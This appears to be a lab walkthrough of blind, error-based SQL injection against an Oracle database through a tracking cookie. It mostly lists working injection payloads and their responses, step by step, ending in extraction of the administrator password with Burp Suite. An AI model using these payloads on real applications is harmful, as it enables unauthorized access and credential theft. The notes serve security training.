BLIND SQL INJECTIONS WITH CONDITIONAL ERRORS

* Vulnerability parameter - tracking cookie

* END GOAL:
* output the administrator password
* login as administrator user

* Analysis:

* 1) prove that the parameter is vulnerable 

* ''

* ' || (select '' from dual) || ' ---> oracle database

* ' || (select '' from dualfkooij) || ' ----> error (this confirms that we are dealing with sqli

* 2) Confirm that the users table exists in the database

* ' || (select '' from users where rownum =1) || ' 
* ---> user table exists

* 3) Confirm that the administrator user exists in the users database

* ' || (select '' from users where username='administrator') || '

* ---> this statement regardless if there is an error or not it will show a 200ok response so... 

* ' || (select CASE WHEN (1=0) THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '

* ' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator') || '

* ----> internal server error ----> administrator exists 

* first the FROM section of the statement is performed, if there is a username administrator is there only then will the select section of the statement will be executed we can use this to our advantage by making 1=1 and check if the administrator username was there or not

* ' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='jbjkkjnkj') || '

* -----> 200ok response -----> this means jbjkkjnkj user does not exist

* 4) Determine the length of the password

* ' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator' and LENGTH(password)>1) || '
* ---> 200ok response at 20 ----> length of password is 20
* ----> 20 charecters

* 5)Output the administrator password

* ' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator' and substr(password,1,1)='a') || '

* we get a 200response which means a is not the first charecter, so now brute force it in burp suite

* we get the first charecter 'e'

* to find all the 20 charecters add 2 payloads in cluster bomb and  start attack

* ------>> this is the password
* ek48eaozklfckrmlh8j9

